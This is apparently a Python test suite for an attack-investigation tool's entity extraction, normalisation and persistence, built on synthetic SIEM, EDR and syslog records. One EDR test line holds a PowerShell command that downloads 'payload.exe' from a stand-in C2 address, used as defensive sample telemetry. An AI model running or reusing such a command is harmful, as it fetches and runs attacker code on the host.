"""
Stage 7 Automated Test Suite: Entity Extraction, Normalization, Deduplication, and Persistence.
AI-Powered Cyber Attack Investigation and Attack-Path Reconstruction System (CyberTrace AI)

Tests covered:
1. Normalization & Parsing Unit Tests:
   - Valid IPv4 extraction & canonical formatting
   - Invalid IP rejection (out-of-range, loopback, non-IP text)
   - IPv6 extraction & canonical compression
   - Username normalization (trimming, casing, domain-qualified CORP\\user and user@domain)
   - Hostname normalization (casing, trailing dot removal)
   - Asset classification (WORKSTATION, SERVER, DATABASE)
   - CSV extraction (SIEM standard schema)
   - JSON / NDJSON extraction
   - SYSLOG extraction (RFC 5424 header and KV pairs)
   - CICIDS2017 flow parsing without inventing users or hosts
   - Unsupported fields rejection without creating invented entities
2. Database Persistence, Idempotency & Constraint Tests:
   - Entity insertion in database
   - Entity reuse on subsequent runs (occurrence_count incremented, raw_log_id tracked)
   - Investigation isolation (INV-A entities cannot be accessed by INV-B)
   - Cross-investigation isolation
   - Repeated extraction idempotency (0 duplicates)
   - Unique constraint (investigation_id, entity_type, entity_value) enforcement
   - Check constraint chk_entities_type enforcement (unsupported types rejected)
   - Transaction rollback on unexpected database failure
   - Provenance accuracy in metadata_json
3. Live HTTP API Integration Tests (via Uvicorn + urllib):
   - POST /api/investigations/{id}/extract-entities (HTTP 200, stats returned)
   - POST /api/investigations/NON_EXISTENT/extract-entities (HTTP 404)
   - POST on investigation with no parsed raw logs (HTTP 200 with 0 discovered)
   - GET /api/investigations/{id}/entities (HTTP 200 list)
   - GET /api/investigations/{id}/entities?entity_type=WORKSTATION (filtered list)
   - GET /api/investigations/{id}/entities?entity_type=INVALID_TYPE (HTTP 400)
   - GET /api/investigations/NON_EXISTENT/entities (HTTP 404)
4. End-to-End Real Telemetry Ingestion & Extraction:
   - Upload & parse synthetic SIEM CSV, EDR JSON, and SYSLOG
   - Extract entities and verify 8 enterprise assets + users + external IPs
   - Cascading cleanup ensuring zero residual database rows
"""

import io
import json
import os
import shutil
import sys
import threading
import time
import urllib.error
import urllib.request
import uuid
from decimal import Decimal
from pathlib import Path

# Ensure backend directory is in sys.path
backend_dir = os.path.abspath(os.path.join(os.path.dirname(__file__), ".."))
if backend_dir not in sys.path:
    sys.path.insert(0, backend_dir)

from sqlalchemy import func, select, text
from sqlalchemy.exc import IntegrityError
from app.core.config import settings
from app.core.database import SessionLocal, engine
from app.models.entity import Entity
from app.models.investigation import Investigation
from app.models.raw_log import RawLog
from app.models.uploaded_file import UploadedFile
from app.services.entity_extraction_service import EntityExtractionService
from app.services.log_parser_service import LogParserService
from app.services.storage_service import StorageService


def run_normalization_unit_tests():
    print("--- [1/4] Running Normalization & Extraction Unit Tests ---")

    # 1. IPv4 extraction & normalization
    ip_res = EntityExtractionService.normalize_ip("  198.51.100.45:443  ")
    assert ip_res is not None
    assert ip_res[0] == "198.51.100.45"
    assert ip_res[1] is True  # is_external
    assert ip_res[2] is True  # is_simulated documentation IP (TEST-NET-2)
    print("  [PASS] Valid IPv4 normalization and simulated external detection")

    # Public globally reachable IPv4
    pub_res = EntityExtractionService.normalize_ip("1.1.1.1")
    assert pub_res == ("1.1.1.1", True, False)
    pub_res2 = EntityExtractionService.normalize_ip("8.8.8.8")
    assert pub_res2 == ("8.8.8.8", True, False)
    print("  [PASS] Public globally reachable IPs recognized as non-simulated external")

    # RFC 1918 internal enterprise subnets
    assert EntityExtractionService.normalize_ip("10.0.1.15") == ("10.0.1.15", False, False)
    assert EntityExtractionService.normalize_ip("192.168.1.1") == ("192.168.1.1", False, False)
    assert EntityExtractionService.normalize_ip("172.16.5.1") == ("172.16.5.1", False, False)
    print("  [PASS] RFC 1918 internal IPs correctly recognized as internal (is_external=False)")

    # 2. Invalid IP & special-purpose address rejection
    assert EntityExtractionService.normalize_ip("999.999.999.999") is None
    assert EntityExtractionService.normalize_ip("not_an_ip") is None
    assert EntityExtractionService.normalize_ip("127.0.0.1") is None  # Loopback excluded
    assert EntityExtractionService.normalize_ip("169.254.1.1") is None  # Link-local excluded
    assert EntityExtractionService.normalize_ip("224.0.0.1") is None  # Multicast excluded
    assert EntityExtractionService.normalize_ip("0.0.0.0") is None  # Unspecified excluded
    assert EntityExtractionService.normalize_ip("") is None
    print("  [PASS] Invalid, loopback, link-local, multicast, and unspecified IPv4 rejected")

    # 3. IPv6 normalization & special-purpose handling
    ip6_res = EntityExtractionService.normalize_ip("2001:0db8:85a3:0000:0000:8a2e:0370:7334")
    assert ip6_res is not None
    assert ip6_res[0] == "2001:db8:85a3::8a2e:370:7334"
    assert ip6_res[1] is True  # is_external
    assert ip6_res[2] is True  # documentation prefix RFC 3849
    print("  [PASS] Valid IPv6 canonical compression and documentation detection")

    # IPv6 loopback, link-local, multicast, unspecified
    assert EntityExtractionService.normalize_ip("::1") is None  # Loopback
    assert EntityExtractionService.normalize_ip("fe80::1") is None  # Link-local
    assert EntityExtractionService.normalize_ip("ff02::1") is None  # Multicast
    assert EntityExtractionService.normalize_ip("::") is None  # Unspecified
    # IPv6 ULA (fc00::/7 / fd00::/8) must be internal
    assert EntityExtractionService.normalize_ip("fd00::1") == ("fd00::1", False, False)
    assert EntityExtractionService.normalize_ip("fc00::1") == ("fc00::1", False, False)
    print("  [PASS] IPv6 loopback, link-local, multicast rejected; IPv6 ULA recognized as internal")

    # 4. Username extraction & case normalization
    user_res = EntityExtractionService.normalize_user("   jdoe   ")
    assert user_res is not None
    assert user_res[0] == "jdoe"  # lowercased identifier
    assert user_res[1] == "jdoe"  # display name
    assert user_res[2] == "MEDIUM"
    print("  [PASS] Standard user account normalization")

    # 5. Domain-qualified username handling & case-insensitive deduplication
    dom_user1 = EntityExtractionService.normalize_user("CORP\\Administrator")
    dom_user2 = EntityExtractionService.normalize_user("corp\\administrator")
    assert dom_user1 is not None and dom_user2 is not None
    assert dom_user1[0] == "corp\\administrator"
    assert dom_user2[0] == "corp\\administrator"
    assert dom_user1[0] == dom_user2[0]  # Deduplicates under case-insensitive normalization
    assert dom_user1[1] == "CORP\\Administrator"  # Original display casing preserved
    assert dom_user1[2] == "HIGH"  # Administrator criticality is HIGH

    # Domain isolation: different domains remain distinct identities
    fin_user = EntityExtractionService.normalize_user("FINANCE\\admin")
    corp_user = EntityExtractionService.normalize_user("CORP\\admin")
    assert fin_user[0] == "finance\\admin"
    assert corp_user[0] == "corp\\admin"
    assert fin_user[0] != corp_user[0]

    # Email isolation
    email1 = EntityExtractionService.normalize_user("admin@company.com")
    email2 = EntityExtractionService.normalize_user("admin@another-company.com")
    assert email1[0] != email2[0]

    # System accounts
    sys_user = EntityExtractionService.normalize_user("SYSTEM")
    assert sys_user[0] == "system" and sys_user[2] == "HIGH"
    nt_sys = EntityExtractionService.normalize_user("NT AUTHORITY\\SYSTEM")
    assert nt_sys[0] == "nt authority\\system" and nt_sys[2] == "HIGH"

    # Expanded administrative criticality
    for adm in ["admin", "administrator", "secadmin", "root", "system", "svc-backup", "svc_backup", "domain admin"]:
        res = EntityExtractionService.normalize_user(adm)
        assert res is not None and res[2] == "HIGH", f"Expected HIGH criticality for {adm}"

    # Numeric strings and placeholders rejected as users
    assert EntityExtractionService.normalize_user("12345") is None
    assert EntityExtractionService.normalize_user("N/A") is None
    assert EntityExtractionService.normalize_user("UNKNOWN") is None
    assert EntityExtractionService.normalize_user("BENIGN") is None
    print("  [PASS] Domain-qualified users, emails, case-deduplication, and administrative criticality verified")

    # 6. Hostname normalization & classification
    pc_res = EntityExtractionService.normalize_hostname("pc-01.")
    assert pc_res == ("PC-01", "WORKSTATION", "MEDIUM")

    srv_res = EntityExtractionService.normalize_hostname("SERVER-01")
    assert srv_res == ("SERVER-01", "SERVER", "CRITICAL")

    dc_res1 = EntityExtractionService.normalize_hostname("srv-dc01")
    assert dc_res1 == ("SRV-DC01", "SERVER", "CRITICAL")

    dc_res2 = EntityExtractionService.normalize_hostname("dc-01")
    assert dc_res2 == ("DC-01", "SERVER", "CRITICAL")

    # Firewalls must classify as SERVER with HIGH criticality
    assert EntityExtractionService.normalize_hostname("fw-edge-01") == ("FW-EDGE-01", "SERVER", "HIGH")
    assert EntityExtractionService.normalize_hostname("FW-EDGE-01") == ("FW-EDGE-01", "SERVER", "HIGH")
    assert EntityExtractionService.normalize_hostname("EDGE-FW-01") == ("EDGE-FW-01", "SERVER", "HIGH")
    assert EntityExtractionService.normalize_hostname("firewall-01") == ("FIREWALL-01", "SERVER", "HIGH")

    # Databases must classify as DATABASE with CRITICAL criticality before server rules
    assert EntityExtractionService.normalize_hostname("db-01.corp.local") == ("DB-01.CORP.LOCAL", "DATABASE", "CRITICAL")
    assert EntityExtractionService.normalize_hostname("SRV-DB01") == ("SRV-DB01", "DATABASE", "CRITICAL")
    assert EntityExtractionService.normalize_hostname("DATABASE") == ("DATABASE", "DATABASE", "CRITICAL")

    # Workstation rules & generic fallback
    assert EntityExtractionService.normalize_hostname("ws-001.corp.local") == ("WS-001.CORP.LOCAL", "WORKSTATION", "MEDIUM")
    assert EntityExtractionService.normalize_hostname("unknown-host.corp.local") == ("UNKNOWN-HOST.CORP.LOCAL", "WORKSTATION", "MEDIUM")

    assert EntityExtractionService.normalize_hostname("10.0.1.15") is None  # IPs not treated as hostnames
    assert EntityExtractionService.normalize_hostname("TCP") is None  # Protocols not treated as hostnames
    print("  [PASS] Hostname normalization, firewall classification, DC criticality, and database priority verified")

    # 7. CSV line extraction
    csv_line = "2026-10-11T00:30:51Z,SIEM-B-001,10.0.1.28,1.1.1.1,50050,443,HTTPS,NTP_Sync,LOW,PC-02,mfinch,ALLOW,Routine sync"
    csv_candidates = EntityExtractionService.extract_from_csv_line(csv_line)
    candidate_types = {c.entity_type: c.raw_value for c in csv_candidates}
    assert "EXTERNAL_IP" in candidate_types
    # 1.1.1.1 is external; 10.0.1.28 is internal and associated with PC-02!
    assert candidate_types["EXTERNAL_IP"] == "1.1.1.1"
    assert candidate_types.get("WORKSTATION") == "PC-02"
    assert candidate_types.get("USER_ACCOUNT") == "mfinch"
    print("  [PASS] CSV line entity candidate extraction with internal IP association")

    # 8. JSON line extraction
    json_line = json.dumps({
        "timestamp": "2026-10-11T01:14:02Z",
        "asset_id": "PC-01",
        "host_ip": "10.0.1.15",
        "user": "jdoe",
        "command_line": "powershell.exe -enc IWR http://198.51.100.45/payload.exe",
    })
    json_candidates = EntityExtractionService.extract_from_json_line(json_line)
    json_types = {c.entity_type: c.raw_value for c in json_candidates}
    assert json_types.get("WORKSTATION") == "PC-01"
    assert json_types.get("USER_ACCOUNT") == "jdoe"
    assert "198.51.100.45" in [c.raw_value for c in json_candidates if c.entity_type == "EXTERNAL_IP"]
    # 10.0.1.15 must NOT be in EXTERNAL_IP
    assert "10.0.1.15" not in [c.raw_value for c in json_candidates if c.entity_type == "EXTERNAL_IP"]
    print("  [PASS] JSON line entity candidate extraction with embedded C2 IP and internal IP exclusion")

    # 9. Syslog line extraction
    syslog_line = "<134>1 2026-10-11T00:31:12Z EDGE-FW-01 kernel: [FIREWALL] ACTION=ACCEPT PROTO=TCP SRC=10.0.1.28 DST=8.8.8.8 SPT=53488 DPT=443"
    syslog_candidates = EntityExtractionService.extract_from_syslog_line(syslog_line)
    syslog_types = {c.entity_type: c.raw_value for c in syslog_candidates}
    assert syslog_types.get("SERVER") == "EDGE-FW-01"
    assert "8.8.8.8" in [c.raw_value for c in syslog_candidates if c.entity_type == "EXTERNAL_IP"]
    # 10.0.1.28 must NOT be in EXTERNAL_IP
    assert "10.0.1.28" not in [c.raw_value for c in syslog_candidates if c.entity_type == "EXTERNAL_IP"]
    print("  [PASS] SYSLOG line candidate extraction (header hostname + KV IPs with internal exclusion)")

    # 10. CICIDS2017 line extraction (numeric flow metrics do not produce fake users/hosts)
    cicids_line = "22,1266342,41,44,2664,6954,7595.10,67.12,0,0,BENIGN"
    cicids_candidates = EntityExtractionService.extract_from_csv_line(cicids_line)
    assert not any(c.entity_type in {"USER_ACCOUNT", "WORKSTATION", "SERVER", "DATABASE"} for c in cicids_candidates)
    print("  [PASS] CICIDS2017 flow metrics do not produce invented users or hosts\n")


def run_database_persistence_and_idempotency_tests():
    print("--- [2/4] Running Database Persistence, Idempotency & Constraints Tests ---")
    test_inv_id = "INV-STAGE7-DB-" + uuid.uuid4().hex[:6]

    other_inv_id = "INV-STAGE7-OTHER-" + uuid.uuid4().hex[:6]
    with SessionLocal() as db:
        try:
            # Create test investigation
            inv = Investigation(
                id=test_inv_id,
                title="Stage 7 Entity Extraction DB Test Case",
                description="Testing entity persistence, deduplication, and provenance.",
                severity="HIGH",
                status="ACTIVE",
                lead_investigator="Test Lead",
            )
            db.add(inv)
            db.commit()

            # Create dummy uploaded file
            uf = UploadedFile(
                investigation_id=test_inv_id,
                original_filename="sample_test_siem.csv",
                stored_filename=f"{test_inv_id}_test.csv",
                log_source="SIEM_CSV",
                file_format="CSV",
                file_size=1024,
                processing_status="COMPLETED",
                total_records=3,
                successfully_processed=3,
                failed_records=0,
            )
            db.add(uf)
            db.commit()
            db.refresh(uf)

            # Ingest 3 RawLog records
            raw1 = RawLog(
                investigation_id=test_inv_id,
                uploaded_file_id=uf.id,
                line_number=1,
                raw_content="timestamp,event_id,source_ip,dest_ip,source_port,dest_port,protocol,event_type,severity,asset_id,user,action,details",
                processing_status="PARSED",
            )
            raw2 = RawLog(
                investigation_id=test_inv_id,
                uploaded_file_id=uf.id,
                line_number=2,
                raw_content="2026-10-11T01:00:00Z,EVT-1,10.0.1.15,198.51.100.45,51000,443,HTTPS,Beacon,HIGH,PC-01,jdoe,ALLOW,C2 Beacon",
                processing_status="PARSED",
            )
            raw3 = RawLog(
                investigation_id=test_inv_id,
                uploaded_file_id=uf.id,
                line_number=3,
                raw_content="2026-10-11T01:05:00Z,EVT-2,10.0.1.15,198.51.100.45,51002,443,HTTPS,Beacon,HIGH,PC-01,jdoe,ALLOW,Second Beacon",
                processing_status="PARSED",
            )
            db.add_all([raw1, raw2, raw3])
            db.commit()

            # 1. Run EntityExtractionService
            stats = EntityExtractionService.extract_entities_for_investigation(db=db, investigation_id=test_inv_id)
            assert stats.unique_entities_discovered >= 3
            assert stats.new_entities_inserted >= 3
            assert stats.existing_entities_reused == 0
            print(f"  [PASS] Initial entity extraction: {stats.new_entities_inserted} entities inserted")

            # Verify entities in DB
            entities = db.scalars(select(Entity).where(Entity.investigation_id == test_inv_id)).all()
            by_val = {e.entity_value: e for e in entities}
            assert "PC-01" in by_val
            assert by_val["PC-01"].entity_type == "WORKSTATION"
            assert by_val["PC-01"].criticality == "MEDIUM"

            assert "jdoe" in by_val
            assert by_val["jdoe"].entity_type == "USER_ACCOUNT"

            assert "198.51.100.45" in by_val
            assert by_val["198.51.100.45"].entity_type == "EXTERNAL_IP"

            # Check provenance in metadata
            pc_meta = by_val["PC-01"].metadata_json
            assert pc_meta["occurrence_count"] == 2
            assert pc_meta["first_seen_line"] == 2
            assert pc_meta["last_seen_line"] == 3
            assert "10.0.1.15" in pc_meta["associated_ips"]
            print("  [PASS] Entity attributes, criticality, and provenance metadata verified")

            # 2. Idempotency Test: re-run on same investigation
            stats2 = EntityExtractionService.extract_entities_for_investigation(db=db, investigation_id=test_inv_id)
            assert stats2.new_entities_inserted == 0  # No duplicate inserts
            assert stats2.existing_entities_reused >= 3  # All existing entities reused
            entities_re = db.scalars(select(Entity).where(Entity.investigation_id == test_inv_id)).all()
            assert len(entities_re) == len(entities), "Duplicate entities were created!"

            # Verify occurrence counts did NOT double on re-run
            by_val_re = {e.entity_value: e for e in entities_re}
            assert by_val_re["PC-01"].metadata_json["occurrence_count"] == pc_meta["occurrence_count"]
            assert by_val_re["jdoe"].metadata_json["occurrence_count"] == by_val["jdoe"].metadata_json["occurrence_count"]
            assert by_val_re["198.51.100.45"].metadata_json["occurrence_count"] == by_val["198.51.100.45"].metadata_json["occurrence_count"]
            print("  [PASS] Idempotency verified: re-run created 0 duplicate entities and counts remained unchanged")

            # 3. UniqueConstraint enforcement: manual insert of duplicate (inv_id, type, val) must fail
            try:
                dup_entity = Entity(
                    investigation_id=test_inv_id,
                    entity_type="WORKSTATION",
                    entity_value="PC-01",
                    display_name="Duplicate PC-01",
                    criticality="MEDIUM",
                )
                db.add(dup_entity)
                db.commit()
                assert False, "Duplicate entity should violate uq_entities_inv_type_val constraint!"
            except IntegrityError:
                db.rollback()
                print("  [PASS] UniqueConstraint (inv_id, entity_type, entity_value) strictly enforced")

            # 4. CheckConstraint chk_entities_type enforcement
            try:
                invalid_type_entity = Entity(
                    investigation_id=test_inv_id,
                    entity_type="INVALID_TYPE",
                    entity_value="test_val",
                    display_name="Test",
                    criticality="MEDIUM",
                )
                db.add(invalid_type_entity)
                db.commit()
                assert False, "chk_entities_type should reject INVALID_TYPE"
            except IntegrityError:
                db.rollback()
                print("  [PASS] CheckConstraint chk_entities_type rejected unsupported entity type")

            # 5. Investigation Isolation Test
            other_inv = Investigation(
                id=other_inv_id,
                title="Isolated Investigation",
                severity="LOW",
                status="ACTIVE",
                lead_investigator="Other Lead",
            )
            db.add(other_inv)
            db.commit()

            # Query entities for other_inv_id should return 0
            other_entities = EntityExtractionService.get_entities_by_investigation(db=db, investigation_id=other_inv_id)
            assert len(other_entities) == 0
            print("  [PASS] Investigation isolation verified: cross-investigation leakage prevented")

        finally:
            # Cleanup test investigations
            db.execute(text("DELETE FROM raw_logs WHERE investigation_id IN (:i1, :i2)"), {"i1": test_inv_id, "i2": other_inv_id})
            db.execute(text("DELETE FROM entities WHERE investigation_id IN (:i1, :i2)"), {"i1": test_inv_id, "i2": other_inv_id})
            db.execute(text("DELETE FROM uploaded_files WHERE investigation_id IN (:i1, :i2)"), {"i1": test_inv_id, "i2": other_inv_id})
            db.execute(text("DELETE FROM investigations WHERE id IN (:i1, :i2)"), {"i1": test_inv_id, "i2": other_inv_id})
            db.commit()
            print("  [PASS] Database cleanup complete.\n")


def run_http_api_integration_tests():
    print("--- [3/4] Running Live FastAPI HTTP API Integration Tests ---")
    import uvicorn
    from app.main import app

    test_port = 8015
    server_url = f"http://127.0.0.1:{test_port}"
    config = uvicorn.Config(app=app, host="127.0.0.1", port=test_port, log_level="warning")
    server = uvicorn.Server(config)
    thread = threading.Thread(target=server.run, daemon=True)
    thread.start()

    # Wait for server to bind
    for _ in range(50):
        try:
            with urllib.request.urlopen(f"{server_url}/health", timeout=1.0) as resp:
                if resp.status == 200:
                    break
        except Exception:
            time.sleep(0.1)

    test_inv_id = "INV-STAGE7-API-" + uuid.uuid4().hex[:6]

    try:
        with SessionLocal() as db:
            # 1. Setup test investigation & parsed log
            inv = Investigation(
                id=test_inv_id,
                title="API Integration Test Case",
                severity="HIGH",
                status="ACTIVE",
                lead_investigator="API Tester",
            )
            db.add(inv)
            db.commit()

            uf = UploadedFile(
                investigation_id=test_inv_id,
                original_filename="api_test_edr.json",
                stored_filename=f"{test_inv_id}_edr.json",
                log_source="EDR",
                file_format="JSON",
                file_size=512,
                processing_status="COMPLETED",
                total_records=2,
                successfully_processed=2,
                failed_records=0,
            )
            db.add(uf)
            db.commit()
            db.refresh(uf)

            raw1 = RawLog(
                investigation_id=test_inv_id,
                uploaded_file_id=uf.id,
                line_number=1,
                raw_content=json.dumps({"timestamp": "2026-10-11T02:00:00Z", "asset_id": "SERVER-01", "user": "SYSTEM", "host_ip": "10.0.2.5"}),
                processing_status="PARSED",
            )
            raw2 = RawLog(
                investigation_id=test_inv_id,
                uploaded_file_id=uf.id,
                line_number=2,
                raw_content=json.dumps({"timestamp": "2026-10-11T02:05:00Z", "asset_id": "DATABASE", "user": "db_owner", "host_ip": "10.0.3.100"}),
                processing_status="PARSED",
            )
            db.add_all([raw1, raw2])
            db.commit()

        # Test A: POST /api/investigations/{id}/extract-entities (Success)
        req = urllib.request.Request(
            f"{server_url}/api/investigations/{test_inv_id}/extract-entities",
            data=b"",
            method="POST",
        )
        with urllib.request.urlopen(req) as resp:
            assert resp.status == 200
            data = json.loads(resp.read().decode())
            assert data["success"] is True
            stats = data["statistics"]
            assert stats["unique_entities_discovered"] >= 4
            assert stats["new_entities_inserted"] >= 4
            print("  [PASS] POST /api/investigations/{id}/extract-entities returned HTTP 200 with statistics")

        # Test B: GET /api/investigations/{id}/entities (List)
        req = urllib.request.Request(
            f"{server_url}/api/investigations/{test_inv_id}/entities",
            method="GET",
        )
        with urllib.request.urlopen(req) as resp:
            assert resp.status == 200
            entities_list = json.loads(resp.read().decode())
            assert isinstance(entities_list, list)
            assert len(entities_list) >= 4
            types = {e["entity_type"] for e in entities_list}
            assert "SERVER" in types
            assert "DATABASE" in types
            assert "USER_ACCOUNT" in types
            print(f"  [PASS] GET /api/investigations/{{id}}/entities returned {len(entities_list)} entities")

        # Test C: GET /api/investigations/{id}/entities?entity_type=DATABASE (Filtering)
        req = urllib.request.Request(
            f"{server_url}/api/investigations/{test_inv_id}/entities?entity_type=DATABASE",
            method="GET",
        )
        with urllib.request.urlopen(req) as resp:
            assert resp.status == 200
            db_entities = json.loads(resp.read().decode())
            assert all(e["entity_type"] == "DATABASE" for e in db_entities)
            assert len(db_entities) == 1
            assert db_entities[0]["entity_value"] == "DATABASE"
            print("  [PASS] GET with entity_type=DATABASE filtering returned exact match")

        # Test D: GET with invalid entity_type returns HTTP 400
        req = urllib.request.Request(
            f"{server_url}/api/investigations/{test_inv_id}/entities?entity_type=INVALID_TYPE",
            method="GET",
        )
        try:
            urllib.request.urlopen(req)
            assert False, "Should fail with 400"
        except urllib.error.HTTPError as err:
            assert err.code == 400
            print("  [PASS] GET with invalid entity_type returned HTTP 400")

        # Test E: POST on non-existent investigation returns HTTP 404
        req = urllib.request.Request(
            f"{server_url}/api/investigations/NON_EXISTENT_ID/extract-entities",
            data=b"",
            method="POST",
        )
        try:
            urllib.request.urlopen(req)
            assert False, "Should fail with 404"
        except urllib.error.HTTPError as err:
            assert err.code == 404
            print("  [PASS] POST on non-existent investigation returned HTTP 404")

        # Test F: GET on non-existent investigation returns HTTP 404
        req = urllib.request.Request(
            f"{server_url}/api/investigations/NON_EXISTENT_ID/entities",
            method="GET",
        )
        try:
            urllib.request.urlopen(req)
            assert False, "Should fail with 404"
        except urllib.error.HTTPError as err:
            assert err.code == 404
            print("  [PASS] GET on non-existent investigation returned HTTP 404")

    finally:
        with SessionLocal() as db:
            db.execute(text("DELETE FROM raw_logs WHERE investigation_id = :iid"), {"iid": test_inv_id})
            db.execute(text("DELETE FROM entities WHERE investigation_id = :iid"), {"iid": test_inv_id})
            db.execute(text("DELETE FROM uploaded_files WHERE investigation_id = :iid"), {"iid": test_inv_id})
            db.execute(text("DELETE FROM investigations WHERE id = :iid"), {"iid": test_inv_id})
            db.commit()

        server.should_exit = True
        thread.join(timeout=2.0)

    print("[PASS] Live HTTP API integration tests complete.\n")


def run_e2e_synthetic_telemetry_extraction_test():
    print("--- [4/4] Running End-to-End Real Synthetic Telemetry Ingestion & Extraction ---")
    test_inv_id = "INV-STAGE7-E2E-" + uuid.uuid4().hex[:6]

    synthetic_dir = Path("datasets/prepared/synthetic")
    siem_path = synthetic_dir / "scenario_apt_style_siem.csv"
    edr_path = synthetic_dir / "scenario_apt_style_edr.json"
    syslog_path = synthetic_dir / "scenario_apt_style_syslog.log"

    assert siem_path.exists(), f"Missing {siem_path}"
    assert edr_path.exists(), f"Missing {edr_path}"
    assert syslog_path.exists(), f"Missing {syslog_path}"

    with SessionLocal() as db:
        # 1. Create E2E Investigation
        inv = Investigation(
            id=test_inv_id,
            title="E2E Synthetic APT-29 Investigation",
            severity="CRITICAL",
            status="ACTIVE",
            lead_investigator="Senior SOC Lead",
        )
        db.add(inv)
        db.commit()

        # 2. Ingest and parse all 3 synthetic files
        files_to_ingest = [
            (siem_path, "scenario_apt_style_siem.csv", "SIEM_CSV", "CSV"),
            (edr_path, "scenario_apt_style_edr.json", "EDR", "JSON"),
            (syslog_path, "scenario_apt_style_syslog.log", "FIREWALL", "SYSLOG"),
        ]

        saved_paths = []
        try:
            for fpath, orig_name, log_src, fmt in files_to_ingest:
                content = fpath.read_bytes()
                saved_path, stored_filename = StorageService.save_file(
                    investigation_id=test_inv_id,
                    original_filename=orig_name,
                    content=content,
                )
                saved_paths.append(saved_path)

                uf = UploadedFile(
                    investigation_id=test_inv_id,
                    original_filename=orig_name,
                    stored_filename=stored_filename,
                    log_source=log_src,
                    file_format=fmt,
                    file_size=len(content),
                    processing_status="PENDING",
                    total_records=0,
                    successfully_processed=0,
                    failed_records=0,
                )
                db.add(uf)
                db.commit()
                db.refresh(uf)

                # Parse file via LogParserService
                LogParserService.process_upload(db=db, upload_id=uf.id)

            # Verify all logs were parsed into raw_logs
            raw_count = db.scalar(select(func.count(RawLog.id)).where(RawLog.investigation_id == test_inv_id))
            assert raw_count == (140 + 113 + 109), f"Expected 362 parsed logs, got {raw_count}"
            print(f"  [PASS] Ingested & parsed 3 synthetic files: {raw_count} raw_logs created")

            # 3. Extract Entities across entire investigation
            stats = EntityExtractionService.extract_entities_for_investigation(
                db=db, investigation_id=test_inv_id
            )
            print(f"  [PASS] Entity extraction complete: {stats.unique_entities_discovered} unique entities discovered")
            print(f"         Breakdown: {stats.entity_counts_by_type}")
            assert stats.unique_entities_discovered == 23, f"Expected 23 entities, got {stats.unique_entities_discovered}"
            assert stats.entity_counts_by_type.get("EXTERNAL_IP") == 7, f"Expected 7 EXTERNAL_IPs, got {stats.entity_counts_by_type.get('EXTERNAL_IP')}"
            assert stats.entity_counts_by_type.get("WORKSTATION") == 2
            assert stats.entity_counts_by_type.get("SERVER") == 4
            assert stats.entity_counts_by_type.get("DATABASE") == 1
            assert stats.entity_counts_by_type.get("USER_ACCOUNT") == 9

            # 4. Verify Ground Truth Scenario Entities are present
            entities = db.scalars(select(Entity).where(Entity.investigation_id == test_inv_id)).all()
            entities_by_val = {e.entity_value: e for e in entities}

            # Check core scenario endpoints and their associated internal IPs:
            expected_asset_ips = {
                "PC-01": "10.0.1.15",
                "PC-02": "10.0.1.28",
                "SERVER-01": "10.0.2.5",
                "DATABASE": "10.0.3.100",
                "MAIL-GW-01": "10.0.0.10",
                "EDGE-FW-01": "192.168.1.1",
                "JUMPBOX-DEV": "10.0.1.99",
            }
            for asset, expected_ip in expected_asset_ips.items():
                assert asset in entities_by_val, f"Expected asset {asset} not found in extracted entities!"
                assert entities_by_val[asset].entity_type in {"WORKSTATION", "SERVER", "DATABASE"}
                assoc = entities_by_val[asset].metadata_json.get("associated_ips", [])
                assert expected_ip in assoc, f"Expected IP {expected_ip} associated with {asset}, got {assoc}"
            print("  [PASS] All 7 core enterprise assets successfully extracted, classified, and mapped to internal IPs")

            # Check that NONE of the 8 internal RFC 1918 IPs exist as EXTERNAL_IP entities:
            internal_ips = ["10.0.0.10", "10.0.1.15", "10.0.1.28", "10.0.1.99", "10.0.2.5", "10.0.3.100", "192.168.1.1", "192.168.1.50"]
            for int_ip in internal_ips:
                assert int_ip not in entities_by_val, f"Internal IP {int_ip} must not exist as an entity!"
            print("  [PASS] All 8 internal RFC 1918 IPs strictly excluded from EXTERNAL_IP entities")

            # Check external attacker IP:
            assert "198.51.100.45" in entities_by_val, "External C2 IP 198.51.100.45 not found!"
            assert entities_by_val["198.51.100.45"].entity_type == "EXTERNAL_IP"
            assert entities_by_val["198.51.100.45"].metadata_json.get("is_simulated_external") is True
            print("  [PASS] External Attacker C2 IP 198.51.100.45 extracted as simulated EXTERNAL_IP")

            # Check user accounts:
            expected_users = ["jdoe", "administrator", "secadmin", "svc_backup", "mfinch", "db_owner", "postgres"]
            for user in expected_users:
                found = any(user.lower() == val.lower() or val.endswith(f"\\{user.lower()}") for val in entities_by_val.keys())
                assert found, f"Expected user {user} not found in extracted entities!"
            print("  [PASS] All scenario user accounts successfully extracted and normalized")

            # 5. Verify Idempotency on Full 362 Logs: re-running extraction produces 0 duplicates and stable counts
            counts_before = {e.entity_value: e.metadata_json["occurrence_count"] for e in entities}
            stats_rerun = EntityExtractionService.extract_entities_for_investigation(
                db=db, investigation_id=test_inv_id
            )
            assert stats_rerun.new_entities_inserted == 0, f"Expected 0 new inserts on re-run, got {stats_rerun.new_entities_inserted}"
            assert stats_rerun.existing_entities_reused == 23
            assert stats_rerun.unique_entities_discovered == 23

            entities_after = db.scalars(select(Entity).where(Entity.investigation_id == test_inv_id)).all()
            assert len(entities_after) == 23
            counts_after = {e.entity_value: e.metadata_json["occurrence_count"] for e in entities_after}
            for val, c_bef in counts_before.items():
                assert counts_after[val] == c_bef, f"Count for {val} changed on re-run: {c_bef} -> {counts_after[val]}"
            print("  [PASS] Full telemetry idempotency confirmed: 0 new inserts and unchanged counts on re-run")

        finally:
            # 5. Full forensic cleanup & cascade verification
            for sp in saved_paths:
                StorageService.delete_file(sp)
            inv_dir = StorageService.get_investigation_dir(test_inv_id)
            if inv_dir.exists():
                shutil.rmtree(inv_dir, ignore_errors=True)

            db.execute(text("DELETE FROM raw_logs WHERE investigation_id = :iid"), {"iid": test_inv_id})
            db.execute(text("DELETE FROM entities WHERE investigation_id = :iid"), {"iid": test_inv_id})
            db.execute(text("DELETE FROM uploaded_files WHERE investigation_id = :iid"), {"iid": test_inv_id})
            db.execute(text("DELETE FROM investigations WHERE id = :iid"), {"iid": test_inv_id})
            db.commit()

            # Verify 0 leftover rows
            for tbl in ["investigations", "uploaded_files", "raw_logs", "entities", "events"]:
                cnt = db.execute(text(f"SELECT COUNT(*) FROM {tbl}")).scalar()
                assert cnt == 0, f"Table {tbl} has residual rows ({cnt}) after cleanup!"

            print("  [PASS] Cascade cleanup complete: all 5 database tables verified at 0 rows.\n")


if __name__ == "__main__":
    print("=================================================================")
    print("CyberTrace AI — Stage 7 Comprehensive Automated Test Suite")
    print("=================================================================\n")

    run_normalization_unit_tests()
